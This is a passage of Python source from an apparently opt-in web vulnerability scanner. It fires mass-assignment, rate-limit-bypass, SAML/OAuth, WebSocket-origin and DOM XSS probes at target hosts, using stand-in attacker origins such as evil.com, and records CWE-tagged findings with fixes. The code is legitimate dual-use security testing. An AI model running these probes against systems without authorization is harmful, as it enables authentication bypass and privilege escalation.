                                "Validate/sanitize input. Use lodash >= 4.17.21, jQuery >= 3.4.0.",
                                ["https://cwe.mitre.org/data/definitions/1321.html"],
                                len(evidence) - 1))
                            break  # Found pollution, move to next param

                    except Exception as e:
                        evidence.append(_ev(
                            url, f"Prototype pollution test error on {param}",
                            str(e), {"parameter": param}, "info", 30, "injection"))

        # Check for vulnerable library versions in JS files
        js_techs = ctx.db.list_tech_fingerprints(ctx.program_id, limit=200)
        for tech in js_techs:
            name = tech.get("name", "").lower()
            version = tech.get("version", "")
            if name in ("lodash", "jquery", "underscore", "merge", "deepmerge", "hoek"):
                result = check_library_version(name, version)
                if result.get("vulnerable"):
                    for detail in result["details"]:
                        evidence.append(_ev(
                            ctx.asset, f"Vulnerable library version: {name}",
                            f"{name}@{version} has known prototype pollution vulnerability in {detail['function']}",
                            {"library": name, "version": version, "function": detail['function'],
                             "fixed_version": detail['fixed_version']},
                            "high", 80, "injection"))
                        findings.append(_finding(
                            f"Vulnerable library: {name}@{version}",
                            f"Library {name} version {version} has known prototype pollution vulnerability "
                            f"in {detail['function']}. Fixed in {detail['fixed_version']}.",
                            "high", 80, ctx.asset, "1321",
                            f"Upgrade {name} to version {detail['fixed_version']} or later.",
                            ["https://cwe.mitre.org/data/definitions/1321.html"],
                            len(evidence) - 1))

        return ModuleOutput(status="completed", score=45 if findings else 0,
                            details={
                                "targets_scanned": len(targets),
                                "endpoints_tested": len(endpoints),
                                "parameters_tested": tested,
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class MassAssignmentChecks(_Base):
    """Opt-in: Mass Assignment and Rate Limit Bypass detection."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("MASS_ASSIGNMENT"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_MASS_ASSIGNMENT=1"})

        try:
            from ..platform.recon.mass_assignment import (
                PRIVILEGE_FIELDS,
                detect_mass_assignment_in_response,
                generate_mass_assignment_payloads,
                generate_rate_limit_bypass_payloads,
                parse_rate_limit_headers,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "mass_assignment module not available"})

        evidence, findings = [], []
        endpoints = ctx.db.list_api_endpoints(ctx.program_id, limit=300)

        # Test mass assignment on write endpoints
        write_methods = {"POST", "PUT", "PATCH"}
        write_endpoints = [e for e in endpoints if e.get("method", "").upper() in write_methods]

        mass_payloads = generate_mass_assignment_payloads()
        tested_mass = 0

        for ep in write_endpoints[:20]:
            if tested_mass >= 30:
                break

            url = ep.get("url") or ""
            method = ep.get("method", "POST").upper()
            params = ep.get("params", [])

            # Get baseline response
            baseline = None
            try:
                if method == "GET":
                    r = await client.get(url)
                else:
                    r = await client.post(url, json={})
                if r.status_code < 500:
                    baseline = r.json() if r.headers.get("content-type", "").startswith("application/json") else {"text": r.text[:500]}
            except Exception:
                pass

            for param in params[:5]:
                if tested_mass >= 30:
                    break

                for payload_obj in mass_payloads[:8]:
                    if tested_mass >= 30:
                        break

                    test_payload = {param: payload_obj.payload}
                    try:
                        if method == "GET":
                            r = await client.get(url, params=test_payload)
                        else:
                            r = await client.post(url, json=test_payload)

                        tested_mass += 1

                        if r.status_code >= 500:
                            continue

                        test_response = r.json() if r.headers.get("content-type", "").startswith("application/json") else {"text": r.text[:500]}

                        if baseline:
                            vuln, _ev = detect_mass_assignment_in_response(baseline, test_response, test_payload)
                            if vuln:
                                is_privilege = any(f in PRIVILEGE_FIELDS for f in test_payload)
                                severity = "critical" if is_privilege else "high"
                                score = 95 if is_privilege else 85

                                evidence.append(_ev(
                                    url, f"Mass Assignment: {param} -> {next(iter(test_payload.keys()))}",
                                    f"Field '{param}' accepted sensitive value: {json.dumps(test_payload)[:500]}",
                                    {"parameter": param, "payload": test_payload,
                                     "vector": payload_obj.vector.value,
                                     "status": r.status_code, "privilege_escalation": is_privilege},
                                    severity, score, "injection"))

                                findings.append(_finding(
                                    f"Mass Assignment: {url}",
                                    f"Parameter '{param}' accepts additional field '{next(iter(test_payload.keys()))}' "
                                    f"which may lead to {'privilege escalation' if is_privilege else 'unauthorized data modification'}. "
                                    f"Vector: {payload_obj.vector.value}",
                                    severity, score, url, "915" if is_privilege else "1021",
                                    "Implement allowlist of permitted fields. Use DTOs/ViewModels. "
                                    "Disable mass assignment binding. Validate all input.",
                                    ["https://cwe.mitre.org/data/definitions/915.html",
                                     "https://cwe.mitre.org/data/definitions/1021.html"],
                                    len(evidence) - 1))
                                break  # Found mass assignment, move to next param

                    except Exception as e:
                        evidence.append(_ev(
                            url, f"Mass assignment test error on {param}",
                            str(e), {"parameter": param}, "info", 30, "injection"))

        # Test rate limit bypass on sensitive endpoints
        sensitive_paths = ["/login", "/register", "/password", "/reset", "/auth", "/signin", "/signup",
                          "/forgot", "/verify", "/confirm", "/api/auth", "/api/login", "/api/register"]

        rate_endpoints = []
        for ep in endpoints:
            url = ep.get("url", "").lower()
            if any(sp in url for sp in sensitive_paths):
                rate_endpoints.append(ep)

        rate_payloads = generate_rate_limit_bypass_payloads()
        tested_rate = 0

        for ep in rate_endpoints[:15]:
            if tested_rate >= 20:
                break

            url = ep.get("url") or ""
            method = ep.get("method", "POST").upper()

            # Test a few bypass techniques
            for payload_obj in rate_payloads[:5]:
                if tested_rate >= 20:
                    break

                try:
                    # First check baseline
                    if method == "GET":
                        r = await client.get(url, headers=payload_obj.headers, params=payload_obj.params)
                    else:
                        r = await client.post(url, headers=payload_obj.headers, json=payload_obj.params or None)

                    tested_rate += 1

                    # Check if we got through (not 429)
                    if r.status_code == 429:
                        # Rate limited - try with bypass headers
                        continue
                    elif r.status_code < 400:
                        # Check rate limit headers
                        rate_headers = parse_rate_limit_headers(dict(r.headers))
                        if rate_headers:
                            evidence.append(_ev(
                                url, "Rate limit headers detected",
                                f"Headers: {rate_headers}",
                                {"endpoint": url, "headers": rate_headers},
                                "medium", 60, "rate-limit"))

                except Exception as e:
                    evidence.append(_ev(
                        url, "Rate limit test error",
                        str(e), {"endpoint": url}, "info", 30, "rate-limit"))

        return ModuleOutput(status="completed", score=40 if findings else 0,
                            details={
                                "write_endpoints_tested": len(write_endpoints),
                                "rate_endpoints_tested": len(rate_endpoints),
                                "mass_tests": tested_mass,
                                "rate_tests": tested_rate,
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class SamlSsoChecks(_Base):
    """Opt-in: SAML/SSO vulnerability testing."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("SAML_SSO"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_SAML_SSO=1"})

        try:
            from ..platform.recon.saml_sso import (
                OIDC_ENDPOINTS,
                SAML_ENDPOINTS,
                SSOVector,
                generate_saml_payloads,
                generate_sso_payloads,
                test_sso_endpoint,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "saml_sso module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=100)]

        # Test SAML endpoints
        saml_payloads = generate_saml_payloads()
        tested_saml = 0

        for target in targets[:10]:
            if tested_saml >= 20:
                break

            for endpoint in SAML_ENDPOINTS:
                if tested_saml >= 20:
                    break

                url = f"https://{target}{endpoint}"
                for payload in saml_payloads[:5]:
                    if tested_saml >= 20:
                        break

                    try:
                        # Try POST with SAML response
                        r = await client.post(url, data={"SAMLResponse": base64.b64encode(payload.payload.encode()).decode()},
                                             headers={"Content-Type": "application/x-www-form-urlencoded"})
                        tested_saml += 1

                        # Check for successful authentication indicators
                        if r.status_code in (200, 302):
                            # Check if session cookie set
                            if 'session' in r.headers.get('Set-Cookie', '').lower() or \
                               'auth' in r.headers.get('Set-Cookie', '').lower():
                                evidence.append(_ev(
                                    url, f"SAML auth bypass: {payload.name}",
                                    f"SAML payload {payload.name} may have bypassed auth",
                                    {"endpoint": endpoint, "payload": payload.name,
                                     "vector": payload.vector.value, "status": r.status_code},
                                    "critical", 95, "authentication"))
                                findings.append(_finding(
                                    f"SAML Authentication Bypass: {url}",
                                    f"SAML endpoint accepted malicious payload '{payload.name}' ({payload.vector.value}). "
                                    f"May indicate signature validation bypass or other SAML vulnerability.",
                                    "critical", 95, url, "347",
                                    "Implement strict SAML signature validation. Validate all assertions. "
                                    "Check AudienceRestriction, Recipient, NotOnOrAfter. "
                                    "Use established SAML libraries (python3-saml, OpenSAML).",
                                    ["https://cwe.mitre.org/data/definitions/347.html"],
                                    len(evidence) - 1))
                                break

                        # Check for error messages revealing SAML processing
                        if 'saml' in r.text.lower() or 'assertion' in r.text.lower():
                            evidence.append(_ev(
                                url, f"SAML error disclosure: {endpoint}",
                                "SAML-related error message in response",
                                {"endpoint": endpoint, "error_sample": r.text[:500]},
                                "medium", 60, "information-disclosure"))

                    except Exception as e:
                        evidence.append(_ev(
                            url, f"SAML test error on {endpoint}",
                            str(e), {"endpoint": endpoint}, "info", 30, "authentication"))

        # Test OIDC/OAuth endpoints
        sso_payloads = generate_sso_payloads()
        tested_sso = 0

        for target in targets[:10]:
            if tested_sso >= 30:
                break

            for endpoint in OIDC_ENDPOINTS:
                if tested_sso >= 30:
                    break

                url = f"https://{target}{endpoint}"
                for payload in sso_payloads[:3]:
                    if tested_sso >= 30:
                        break

                    try:
                        result = test_sso_endpoint(client, url, payload)
                        tested_sso += 1

                        if 'error' in result:
                            continue

                        # Check for open redirect
                        if payload.vector == SSOVector.OPEN_REDIRECT:
                            location = result.get('location', '')
                            if location and 'attacker.com' in location:
                                evidence.append(_ev(
                                    url, f"Open redirect in {endpoint}",
                                    f"Redirect to attacker-controlled domain: {location}",
                                    {"endpoint": endpoint, "redirect_to": location,
                                     "payload": payload.params.get('redirect_uri')},
                                    "high", 80, "authentication"))
                                findings.append(_finding(
                                    f"Open Redirect in OAuth/OIDC: {url}",
                                    f"OAuth/OIDC endpoint {endpoint} redirects to attacker-controlled domain "
                                    f"via redirect_uri parameter. This can lead to authorization code theft.",
                                    "high", 80, url, "601",
                                    "Validate redirect_uri against pre-registered allowlist. "
                                    "Use exact matching. Implement state parameter.",
                                    ["https://cwe.mitre.org/data/definitions/601.html"],
                                    len(evidence) - 1))

                        # Check for missing state parameter handling
                        if payload.vector == SSOVector.STATE_PARAMETER:
                            if 'state' not in payload.params:
                                # Check if endpoint accepts requests without state
                                if result.get('status_code') in (200, 302):
                                    evidence.append(_ev(
                                        url, f"Missing state parameter accepted: {endpoint}",
                                        "Endpoint accepted request without state parameter",
                                        {"endpoint": endpoint},
                                        "medium", 65, "authentication"))
                                    findings.append(_finding(
                                        f"Missing State Parameter: {url}",
                                        f"OAuth/OIDC endpoint {endpoint} accepts requests without state parameter. "
                                        f"This enables CSRF attacks on the authorization flow.",
                                        "medium", 65, url, "352",
                                        "Require state parameter. Generate cryptographically random state. "
                                        "Validate state on callback.",
                                        ["https://cwe.mitre.org/data/definitions/352.html"],
                                        len(evidence) - 1))

                        # Check for scope escalation
                        if payload.vector == SSOVector.SCOPE_ESCALATION:
                            if 'admin' in payload.params.get('scope', '') or '*' in payload.params.get('scope', ''):
                                if result.get('status_code') in (200, 302):
                                    evidence.append(_ev(
                                        url, f"Scope escalation possible: {endpoint}",
                                        f"Endpoint accepted escalated scope: {payload.params.get('scope')}",
                                        {"endpoint": endpoint, "requested_scope": payload.params.get('scope')},
                                        "high", 75, "authorization"))
                                    findings.append(_finding(
                                        f"Scope Escalation: {url}",
                                        f"OAuth/OIDC endpoint {endpoint} accepted excessive scope "
                                        f"'{payload.params.get('scope')}'. May indicate insufficient scope validation.",
                                        "high", 75, url, "269",
                                        "Validate requested scopes against client configuration. "
                                        "Implement principle of least privilege.",
                                        ["https://cwe.mitre.org/data/definitions/269.html"],
                                        len(evidence) - 1))

                    except Exception as e:
                        evidence.append(_ev(
                            url, f"SSO test error on {endpoint}",
                            str(e), {"endpoint": endpoint}, "info", 30, "authentication"))

        return ModuleOutput(status="completed", score=50 if findings else 0,
                            details={
                                "targets_tested": len(targets),
                                "saml_tests": tested_saml,
                                "sso_tests": tested_sso,
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class WebSocketSecurityChecks(_Base):
    """Opt-in: Enhanced WebSocket security testing."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("WEBSOCKET_SECURITY"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_WEBSOCKET_SECURITY=1"})

        try:
            from ..platform.recon.websocket_security import (
                WebSocketVector,
                analyze_websocket_response,
                discover_websocket_endpoints,
                generate_websocket_payloads,
                test_websocket_handshake,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "websocket_security module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=50)]

        ws_payloads = generate_websocket_payloads()
        tested = 0

        for target in targets[:10]:
            if tested >= 50:
                break

            # Discover WebSocket endpoints
            base_url = f"https://{target}"
            endpoints = discover_websocket_endpoints(client, base_url)

            for endpoint in endpoints[:10]:
                if tested >= 50:
                    break

                # Test handshake with various origins
                origin_tests = [
                    "https://evil.com",
                    "https://target.evil.com",
                    "null",
                    "",
                ]

                for origin in origin_tests:
                    if tested >= 50:
                        break

                    try:
                        # Test handshake
                        handshake_result = await test_websocket_handshake(client, endpoint, {"Origin": origin})
                        tested += 1

                        if "error" not in handshake_result:
                            # Analyze response for vulnerabilities
                            vulns = analyze_websocket_response(handshake_result)
                            for vuln in vulns:
                                evidence.append(_ev(
                                    endpoint.url, f"WebSocket {vuln['type']}",
                                    vuln['description'],
                                    {"endpoint": endpoint.url, "origin": origin, "vuln": vuln},
                                    vuln['severity'], 70 if vuln['severity'] == 'high' else 50, "websocket"))

                                findings.append(_finding(
                                    f"WebSocket {vuln['type'].replace('_', ' ').title()}: {endpoint.url}",
                                    f"WebSocket endpoint {endpoint.url} has {vuln['type']}: {vuln['description']}",
                                    vuln['severity'], 70 if vuln['severity'] == 'high' else 50,
                                    endpoint.url, "346" if vuln['type'] == 'missing_origin_validation' else "693",
                                    "Validate Origin header strictly. Use allowlist of permitted origins. "
                                    "Disable unnecessary subprotocols and extensions.",
                                    ["https://cwe.mitre.org/data/definitions/346.html",
                                     "https://cwe.mitre.org/data/definitions/693.html"],
                                    len(evidence) - 1))

                    except Exception as e:
                        evidence.append(_ev(
                            endpoint.url, "WebSocket handshake test error",
                            str(e), {"endpoint": endpoint.url, "origin": origin}, "info", 30, "websocket"))

                # Test message payloads (would need actual WS connection)
                # For now, test via HTTP upgrade if possible
                test_payloads = [p for p in ws_payloads if p.vector in (
                    WebSocketVector.INJECTION,
                    WebSocketVector.AUTH_BYPASS,
                    WebSocketVector.INFORMATION_DISCLOSURE,
                    WebSocketVector.PROTOCOL_CONFUSION,
                )][:5]

                for payload in test_payloads:
                    if tested >= 50:
                        break

                    try:
                        # Try HTTP POST with upgrade header to test message handling
                        headers = {
                            "Upgrade": "websocket",
                            "Connection": "Upgrade",
                            "Sec-WebSocket-Version": "13",
                            "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ==",
                        }
                        if payload.frames[0].get("headers"):
                            headers.update(payload.frames[0]["headers"])

                        r = await client.post(f"https://{target}/", data=payload.frames[0].get("data", ""), headers=headers)
                        tested += 1

                        # Check for interesting responses
                        if r.status_code in (101, 200, 400, 401, 403, 500):
                            if "error" in r.text.lower() or "exception" in r.text.lower() or "stack" in r.text.lower():
                                evidence.append(_ev(
                                    endpoint.url, f"WebSocket error disclosure: {payload.name}",
                                    f"Server returned error for payload {payload.name}",
                                    {"payload": payload.name, "vector": payload.vector.value,
                                     "status": r.status_code, "response_sample": r.text[:500]},
                                    "medium", 60, "information-disclosure"))
                                findings.append(_finding(
                                    f"WebSocket Error Disclosure: {endpoint.url}",
                                    f"WebSocket endpoint returned error information for payload '{payload.name}'. "
                                    f"May reveal internal implementation details.",
                                    "medium", 60, endpoint.url, "209",
                                    "Implement proper error handling. Don't expose stack traces or internal errors.",
                                    ["https://cwe.mitre.org/data/definitions/209.html"],
                                    len(evidence) - 1))

                    except Exception as e:
                        evidence.append(_ev(
                            endpoint.url, f"WebSocket message test error: {payload.name}",
                            str(e), {"payload": payload.name}, "info", 30, "websocket"))

        return ModuleOutput(status="completed", score=40 if findings else 0,
                            details={
                                "targets_tested": len(targets),
                                "endpoints_discovered": len(endpoints) if 'endpoints' in locals() else 0,
                                "tests_performed": tested,
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class DomXssChecks(_Base):
    """Opt-in: DOM-based XSS and postMessage testing."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        if not _risky_enabled("DOM_XSS"):
            return ModuleOutput(status="skipped",
                                details={"reason": "opt-in via ENUMERATOR_ENABLE_DOM_XSS=1"})

        try:
            from ..platform.recon.dom_xss import (
                POSTMESSAGE_ENDPOINTS,
                PostMessageVector,
                analyze_dom_xss_flow,
                detect_dom_xss_patterns,
                detect_postmessage_patterns,
                generate_dom_xss_payloads,
                generate_postmessage_payloads,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "dom_xss module not available"})

        evidence, findings = [], []
        targets = [t["value"] for t in ctx.db.list_targets(ctx.program_id, limit=50)]

        dom_payloads = generate_dom_xss_payloads()
        pm_payloads = generate_postmessage_payloads()
        tested = 0

        for target in targets[:10]:
            if tested >= 100:
                break

            base_url = f"https://{target}"

            # Test postMessage endpoints
            for endpoint in POSTMESSAGE_ENDPOINTS:
                if tested >= 100:
                    break

                url = f"{base_url}{endpoint}"

                # Test origin validation
                for _payload in [p for p in pm_payloads if p.vector == PostMessageVector.ORIGIN_VALIDATION][:5]:
                    if tested >= 100:
                        break

                    try:
                        # Try to load the page and check for postMessage handlers
                        r = await client.get(url)
                        tested += 1

                        if r.status_code == 200:
                            # Check for postMessage patterns in response
                            pm_findings = detect_postmessage_patterns(r.text)
                            for pf in pm_findings:
                                if 'origin' in pf['code'].lower() and '*'.lower() in pf['code'].lower():
                                    evidence.append(_ev(
                                        url, f"postMessage wildcard origin: {endpoint}",
                                        f"Found postMessage with wildcard origin: {pf['code'][:100]}",
                                        {"endpoint": endpoint, "pattern": pf['name'],
                                         "line": pf['line'], "code": pf['code'][:200]},
                                        "high", 80, "xss"))
                                    findings.append(_finding(
                                        f"postMessage Wildcard Origin: {url}",
                                        f"Endpoint {endpoint} uses postMessage with wildcard origin (*). "
                                        f"This allows any origin to send messages, enabling XSS and data theft.",
                                        "high", 80, url, "346",
                                        "Validate event.origin against allowlist. Never use * for targetOrigin. "
                                        "Check event.source if possible.",
                                        ["https://cwe.mitre.org/data/definitions/346.html"],
                                        len(evidence) - 1))

                            # Check for DOM XSS patterns
                            dom_findings = detect_dom_xss_patterns(r.text)
                            sources = [d for d in dom_findings if d['type'] == 'source']
                            sinks = [d for d in dom_findings if d['type'] == 'sink']

                            if sources and sinks:
                                # Potential DOM XSS flow
                                for source in sources[:3]:
                                    for sink in sinks[:3]:
                                        # Check if there's code between them
                                        if source['line'] < sink['line']:
                                            code_between = '\n'.join(r.text.split('\n')[source['line']:sink['line']])
                                            flow = analyze_dom_xss_flow(source['name'], sink['name'], code_between)
                                            if flow['vulnerable']:
                                                evidence.append(_ev(
                                                    url, f"Potential DOM XSS: {source['name']} -> {sink['name']}",
                                                    f"Data flows from {source['name']} to {sink['name']} without sanitization",
                                                    {"endpoint": endpoint, "source": source['name'],
                                                     "sink": sink['name'], "source_line": source['line'],
                                                     "sink_line": sink['line']},
                                                    "high", 85, "xss"))
                                                findings.append(_finding(
                                                    f"Potential DOM XSS: {url}",
                                                    f"Data from {source['name']} (line {source['line']}) flows to "
                                                    f"{sink['name']} (line {sink['line']}) without proper sanitization. "
                                                    f"This could lead to DOM-based XSS.",
                                                    "high", 85, url, "79",
                                                    "Sanitize all user-controlled data before using in DOM sinks. "
                                                    "Use textContent instead of innerHTML. Implement CSP.",
                                                    ["https://cwe.mitre.org/data/definitions/79.html"],
                                                    len(evidence) - 1))

                    except Exception as e:
                        evidence.append(_ev(
                            url, f"postMessage test error: {endpoint}",
                            str(e), {"endpoint": endpoint}, "info", 30, "xss"))

            # Test DOM XSS via reflected parameters
            test_params = ["q", "search", "query", "keyword", "term", "id", "name", "data", "callback", "jsonp"]
            for param in test_params:
                if tested >= 100:
                    break

                for payload_obj in dom_payloads[:10]:
                    if tested >= 100:
                        break

                    test_url = f"{base_url}/?{param}={urllib.parse.quote(payload_obj.payload)}"
                    try:
                        r = await client.get(test_url)
                        tested += 1

                        if r.status_code == 200:
                            # Check if payload reflected unsanitized
                            if payload_obj.payload in r.text:
                                evidence.append(_ev(
                                    test_url, f"Reflected DOM XSS payload: {param}",
                                    f"Payload reflected in response: {payload_obj.payload[:100]}",
                                    {"parameter": param, "payload": payload_obj.payload[:200],
                                     "vector": payload_obj.vector.value, "sink": payload_obj.sink},
                                    "high", 80, "xss"))
                                findings.append(_finding(
                                    f"Reflected DOM XSS: {test_url}",
                                    f"Parameter '{param}' reflects user input without sanitization. "
                                    f"Payload: {payload_obj.payload[:100]}. "
                                    f"Potential sink: {payload_obj.sink}",
                                    "high", 80, test_url, "79",
                                                    "Implement proper output encoding. Use CSP. "
                                                    "Validate and sanitize all user input.",
                                                    ["https://cwe.mitre.org/data/definitions/79.html"],
                                                    len(evidence) - 1))
                                break

                    except Exception as e:
                        evidence.append(_ev(
                            test_url, f"DOM XSS test error: {param}",
                            str(e), {"parameter": param}, "info", 30, "xss"))

        return ModuleOutput(status="completed", score=50 if findings else 0,
                            details={
                                "targets_tested": len(targets),
                                "postmessage_endpoints_tested": len(POSTMESSAGE_ENDPOINTS),
                                "dom_payloads_tested": len(dom_payloads),
                                "tests_performed": tested,
                                "findings": len(findings),
                            },
                            evidence=evidence, findings=findings)


class ExecutiveReportingChecks(_Base):
    """Executive reporting and risk posture assessment."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        # This module doesn't require opt-in - it generates reports from existing data
        evidence, findings = [], []

        try:
            from ..platform.recon.executive_reporting import (
                AssetRiskProfile,
                ExecutiveReport,
                FindingSummary,
                ProgramRiskPosture,
                ReportFormat,
                RiskLevel,
                TrendDirection,
                calculate_risk_score,
                determine_risk_level,
                export_report_json,
                export_report_markdown,
                generate_executive_summary,
            )
        except ImportError:
            return ModuleOutput(status="skipped",
                                details={"reason": "executive_reporting module not available"})

        # Gather all findings for the program. (list_findings' first
        # positional parameter is `limit`, not program_id — passing the
        # program id positionally plus limit= raised "got multiple
        # values for argument 'limit'" and failed every run.)
        all_findings = []
        for sev in ["critical", "high", "medium", "low", "info", "informational"]:
            findings_list = ctx.db.list_findings(
                program_id=ctx.program_id, severity=sev, limit=1000)
            for f in findings_list:
                f["severity"] = sev
                all_findings.append(f)

        # Normalize to the keys the reporting helpers expect:
        # list_findings returns subdomain/class, while older code read
        # asset/category; "informational" must map to the RiskLevel
        # enum value "info".
        for f in all_findings:
            if f.get("severity") == "informational":
                f["severity"] = "info"
            f["asset"] = f.get("subdomain") or f.get("asset") or ""
            f.setdefault("category", f.get("class") or "unknown")

        if not all_findings:
            return ModuleOutput(status="completed", score=0,
                                details={"message": "No findings to report"},
                                evidence=evidence, findings=findings)

        # Get assets
        targets = ctx.db.list_targets(ctx.program_id, limit=500)
        asset_count = len(targets)

        # Get crown jewels (previously queried list_findings with a
        # nonexistent category= kwarg and read a nonexistent "asset"
        # key; derive from the already-gathered normalized findings).
        crown_jewels = set()
        for f in all_findings:
            if (f.get("class") or "") == "crown-jewel" and f.get("asset"):
                crown_jewels.add(f["asset"])

        # Calculate overall risk score
        risk_score = calculate_risk_score(all_findings)
        overall_risk = determine_risk_level(risk_score.overall)

        # Count findings by severity
        severity_counts = {"critical": 0, "high": 0, "medium": 0, "low": 0, "info": 0}
        category_counts = {}
        asset_type_counts = {}

        for f in all_findings:
            severity_counts[f.get("severity", "info")] += 1
            cat = f.get("category", "unknown")
            category_counts[cat] = category_counts.get(cat, 0) + 1
            atype = f.get("asset_type", "unknown")
            asset_type_counts[atype] = asset_type_counts.get(atype, 0) + 1

        # Build top findings
        top_findings = []
        sorted_findings = sorted(all_findings, key=lambda x: (
            {"critical": 4, "high": 3, "medium": 2, "low": 1, "info": 0}.get(x.get("severity", "info"), 0),
            x.get("cvss_score", 0)
        ), reverse=True)

        for f in sorted_findings[:10]:
            top_findings.append(FindingSummary(
                id=f.get("id", ""),
                title=f.get("title", "Unknown"),
                severity=RiskLevel(f.get("severity", "info")),
                cvss_score=f.get("cvss_score", 0),
                asset=f.get("asset", ""),
                category=f.get("category", ""),
                status=f.get("status", "open"),
                discovered=datetime.fromisoformat(f.get("discovered", datetime.now().isoformat())),
                remediation_deadline=datetime.fromisoformat(f.get("remediation_deadline", "")) if f.get("remediation_deadline") else None,
                business_impact=f.get("business_impact", "medium"),
            ))

        # Build asset risk profiles
        asset_profiles = []
        for target in targets[:20]:
            asset_findings = [f for f in all_findings if f.get("asset") == target["value"]]
            asset_risk = calculate_risk_score(asset_findings, asset_criticality=2.0 if target["value"] in crown_jewels else 1.0)

            asset_severity = {"critical": 0, "high": 0, "medium": 0, "low": 0,
                              "info": 0}
            for f in asset_findings:
                asset_severity[f.get("severity", "info")] += 1

            asset_profiles.append(AssetRiskProfile(
                asset=target["value"],
                asset_type=target.get("type", "subdomain"),
                risk_score=asset_risk,
                critical_findings=asset_severity["critical"],
                high_findings=asset_severity["high"],
                medium_findings=asset_severity["medium"],
                low_findings=asset_severity["low"],
                total_findings=len(asset_findings),
                last_scan=datetime.now(),
                trend=TrendDirection.STABLE,
                crown_jewel=target["value"] in crown_jewels,
            ))

        # Sort by risk score
        asset_profiles.sort(key=lambda x: -x.risk_score.overall)

        # Calculate trend (compare with previous period if available)
        # For now, use stable
        trend = TrendDirection.STABLE

        # Compliance gaps
        compliance_gaps = []
        if severity_counts["critical"] > 0:
            compliance_gaps.append(f"{severity_counts['critical']} critical findings require immediate attention")
        if severity_counts["high"] > 5:
            compliance_gaps.append(f"{severity_counts['high']} high findings exceed threshold")

        compliance_status = {
            "OWASP Top 10": "Partial" if category_counts.get("injection", 0) > 0 else "Compliant",
            "NIST CSF": "Partial" if severity_counts["critical"] > 0 else "Compliant",
            "ISO 27001": "Partial" if category_counts.get("cryptography", 0) > 0 else "Compliant",
            "PCI DSS": "Non-Compliant" if severity_counts["critical"] > 0 else "Compliant",
        }

        # Build risk posture
        risk_posture = ProgramRiskPosture(
            program_id=ctx.program_id,
            program_name=ctx.program_id,  # Would get from DB
            overall_risk=overall_risk,
            risk_score=risk_score,
            asset_count=asset_count,
            critical_assets=len(crown_jewels),
            total_findings=len(all_findings),
            critical_findings=severity_counts["critical"],
            high_findings=severity_counts["high"],
            medium_findings=severity_counts["medium"],
            low_findings=severity_counts["low"],
            findings_by_category=category_counts,
            findings_by_asset_type=asset_type_counts,
            trend=trend,
            last_assessment=datetime.now(),
            compliance_gaps=compliance_gaps,
            top_risks=top_findings,
            remediation_stats={
                "open": sum(1 for f in all_findings if f.get("status") == "open"),
                "in_progress": sum(1 for f in all_findings if f.get("status") == "in_progress"),
                "resolved": sum(1 for f in all_findings if f.get("status") == "resolved"),
                "accepted": sum(1 for f in all_findings if f.get("status") == "accepted"),
            },
            compliance_status=compliance_status,
        )

        # Generate reports
        executive_summary = generate_executive_summary(risk_posture)

        report = ExecutiveReport(
            report_id=f"rpt-{ctx.program_id}-{datetime.now().strftime('%Y%m%d-%H%M%S')}",
            program_id=ctx.program_id,
            program_name=ctx.program_id,
            generated_at=datetime.now(),
            period_start=datetime.now() - timedelta(days=30),
            period_end=datetime.now(),
            format=ReportFormat.EXECUTIVE_SUMMARY,
            executive_summary=executive_summary,
            risk_posture=risk_posture,
            key_metrics={
                "risk_score": risk_score.overall,
                "finding_velocity": len(all_findings) / 30,  # per day
                "remediation_rate": risk_posture.remediation_stats.get("resolved", 0) / max(len(all_findings), 1),
                "critical_asset_coverage": len(crown_jewels) / max(asset_count, 1),
            },
            top_findings=top_findings,
            asset_risk_profiles=asset_profiles,
            trends={"overall": trend.value},
            recommendations=[
                f"Remediate {severity_counts['critical']} critical findings immediately",
                f"Address {severity_counts['high']} high findings within 30 days",
                f"Review {len(crown_jewels)} crown jewel assets for additional protection",
                "Implement continuous monitoring for critical assets",
                "Update incident response procedures based on findings",
            ],
            compliance_status=compliance_status,
        )

        # Export reports
        json_report = export_report_json(report)
        md_report = export_report_markdown(report)

        # Store reports as evidence
        evidence.append(_ev(
            ctx.asset, "Executive Report (JSON)",
            "Executive security risk assessment report in JSON format",
            {"report": json_report},
            "info", 50, "reporting"))

        evidence.append(_ev(
            ctx.asset, "Executive Report (Markdown)",
            "Executive security risk assessment report in Markdown format",
            {"report": md_report},
            "info", 50, "reporting"))

        findings.append(_finding(
            f"Executive Risk Report Generated: {ctx.program_id}",
            f"Executive risk assessment report generated with overall risk level: {overall_risk.value.upper()}. "
            f"Risk score: {risk_score.overall}/100. {len(all_findings)} total findings analyzed.",
            "info", 50, ctx.asset, "1035",
            "Review report and prioritize remediation based on risk scores.",
            ["https://cwe.mitre.org/data/definitions/1035.html"],
            len(evidence) - 1))

        return ModuleOutput(status="completed", score=30,
                            details={
                                "report_id": report.report_id,
                                "overall_risk": overall_risk.value,
                                "risk_score": risk_score.overall,
                                "total_findings": len(all_findings),
                                "assets_analyzed": asset_count,
                                "reports_generated": 2,
                            },
                            evidence=evidence, findings=findings)


class DnsEmailChecks(_Base):
    """Passive: score missing/weak email authentication (SPF/DMARC/DKIM)."""

    rules: list[Any] = []

    async def run(self, ctx, client):
        targets = [t["value"] for t in
                   ctx.db.list_targets(ctx.program_id, limit=500)]
        dns = ctx.db.list_dns_for_targets(targets, limit=5000)
